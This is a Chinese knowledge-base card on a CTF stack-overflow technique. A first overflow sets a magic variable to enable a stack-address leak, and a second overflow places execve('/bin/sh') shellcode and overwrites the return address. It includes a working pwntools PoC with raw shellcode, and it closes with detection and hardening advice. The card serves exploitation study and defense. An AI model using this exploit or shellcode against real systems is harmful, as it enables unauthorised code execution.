---
id: binary-pwn-stack-menu-magic-var-leak-ret2shellcode
title: 菜单程序先溢出覆盖魔数变量启用栈地址泄露，再二次溢出 ret2shellcode
type: scenario
domain: binary
path: binary/pwn/stack
technique: menu-overflow-magic-var-leak-ret2shellcode
tags:
- pwn
- stack-overflow
- ret2shellcode
- stack-leak
- local-variable
- menu
- no-nx
- x86-64
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1265
  verified_at: '2026-12-14T18:31:18+08:00'
  notes: 已对照原文核对：栈布局 buf@rbp-0x30、v11@rbp-0x8、read(0,buf,0x40)、magic 魔数门禁 0x12345678、两阶段溢出与 ret2shellcode PoC 均与原文一致；未复跑二进制。
url: /docs/binary/pwn/stack/binary-pwn-stack-menu-magic-var-leak-ret2shellcode/
draft: false
kb_aliases:
- 魔数变量泄露
- 覆盖校验变量使能泄露
- 两次溢出 ret2shellcode
- read 0x40 栈溢出
- magic 泄露栈地址
---

## 一句话结论

当菜单程序的 `read(0, buf, 0x40)` 可溢出栈缓冲区，且相邻局部变量 `v11` 是泄露函数 `magic()` 的开关（需等于 `0x12345678`）时，先用同一溢出把 `v11` 改成魔数并复位循环计数（payload 只写到 rbp，不碰返回地址），调用泄露分支拿到 `buf` 的栈地址，再二次溢出写入 shellcode 并覆盖返回地址；在无 NX 的栈上直接执行 shellcode。

## 原理

- 栈帧布局：`buf@rbp-0x30`，其后是 `v7/v8/v9/v10`，`v11@rbp-0x8`（unsigned int），`v12@rbp-0x4`（循环计数）；`read(0,&buf,0x40)` 最多写 0x40 字节，覆盖范围可达 saved rbp 与返回地址。
- 泄露门禁：`magic(a1,a2)` 只有在 `a2 == 0x12345678` 时才 `printf("It is magic: [%p]?", a1)`；`a2` 就是按值传入的 `v11`。正常流程下 `v11` 恒为 0，泄露分支不可用。
- 第一次溢出只写 0x30 字节：偏移 0x28 的 `v11` 被写成 `0x12345678`，偏移 0x2c 的 `v12` 被写成 0，saved rbp/返回地址不被触碰，`main` 继续循环并保留后续交互次数。
- 第二次溢出写满 0x40：先用 shellcode 填充到偏移 0x38（返回地址位置），再用泄露到的 `buf` 地址覆盖返回地址；`main` 返回时跳回栈上执行 shellcode。
- 成立前提：二进制无 Canary、NX 关闭、无 PIE（checksec 为 Partial RELRO / NX disabled / No PIE / RWX segments），栈可执行且地址在泄露后确定。
- 为什么两次都要用 `case 3`：泄露函数和溢出入口在同一个菜单里，第一次溢出负责“打开泄露开关”，第二次溢出负责“劫持控制流”，是数据级改写与控制流劫持的组合。

## 触发条件

- x86-64 ELF，无 Canary/NX/PIE（或至少 NX 关闭且无 PIE）。
- 菜单/交互程序用 `read`/`gets` 等把超长输入读进栈缓冲区，缓冲区大小不足以容纳读取长度。
- 缓冲区相邻局部变量参与分支判断，且该分支能打印栈地址（`%p`、`printf`、调试函数等）。
- 程序提供至少 2~3 轮交互，能在覆盖返回地址前先完成泄露。

## 利用步骤

1. checksec 确认无 NX/Canary/PIE；反编译确认 `buf`、`v11`、`v12` 的偏移与 `read` 长度。
2. 第一次选溢出项，发送 `p64(0x12345678)*6`（0x30 字节）：`v11=0x12345678`、`v12=0`，不碰 saved rbp/ret。
3. 选泄露项，解析 `It is magic: [0x...]` 得到 `buf` 栈地址。
4. 第二次选溢出项，发送 `shellcode.ljust(0x38, b'\x00') + p64(buf_addr)`；0x38 字节空间足够放 22~27 字节的 `execve("/bin/sh")` shellcode。
5. 继续交互让 `main` 返回，shellcode 执行后读 flag。

## PoC

```python
from pwn import *
context.arch = 'amd64'
p = process('./target')
shellcode = b"\x31\xf6\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x56\x53\x54\x5f\x6a\x3b\x58\x31\xd2\x0f\x05"  # 22 字节 execve("/bin/sh")

p.sendlineafter(b'choice:', b'3')
p.send(p64(0x12345678) * 6)          # 0x30 字节：v11=0x12345678, v12=0, 不碰返回地址
p.sendlineafter(b'choice:', b'2')
p.recvuntil(b'[')
buf = int(p.recvuntil(b']')[:-1], 16) # 泄露 buf 栈地址
p.sendlineafter(b'choice:', b'3')
p.send(shellcode.ljust(0x38, b'\x00') + p64(buf))
p.sendline(b'cat flag')
p.interactive()
```

## 变体与关联

- 关联：[[binary-pwn-stack-adjacent-local-variable-overwrite-check-bypass]]（同样利用相邻局部变量覆盖，但目标是直接走进 `system("/bin/sh")` 分支；本卡把变量覆盖当作泄露开关，再二次溢出动控制流）。
- 关联：[[binary-pwn-stack-mips-stack-leak-length-tamper-ret2shellcode]]（栈地址泄露 + 长度变量篡改的 MIPS 变体）。
- 变体：门禁变量换成 flag/计数器；泄露换成任意 `%p` 栈/代码指针；NX 开启时泄露后改走 ret2libc/ROP；PIE 开启时先泄露代码基址。
- 边界：没有可用的地址泄露路径，或栈不可执行且无 ROP 链构造条件时，本手法不成立。

## 检测与防御

- 检测：审计 `read` 长度大于缓冲区大小、且缓冲区旁存在参与分支的变量；关注打印栈地址的调试/magic 函数；二进制加固检查（Canary/NX/PIE）。
- 防御：把 `read` 长度限制到缓冲区大小（示例限制到 0x30 即无法覆盖返回地址），开启 Canary/NX/PIE，移除或关闭会打印栈地址的调试分支。
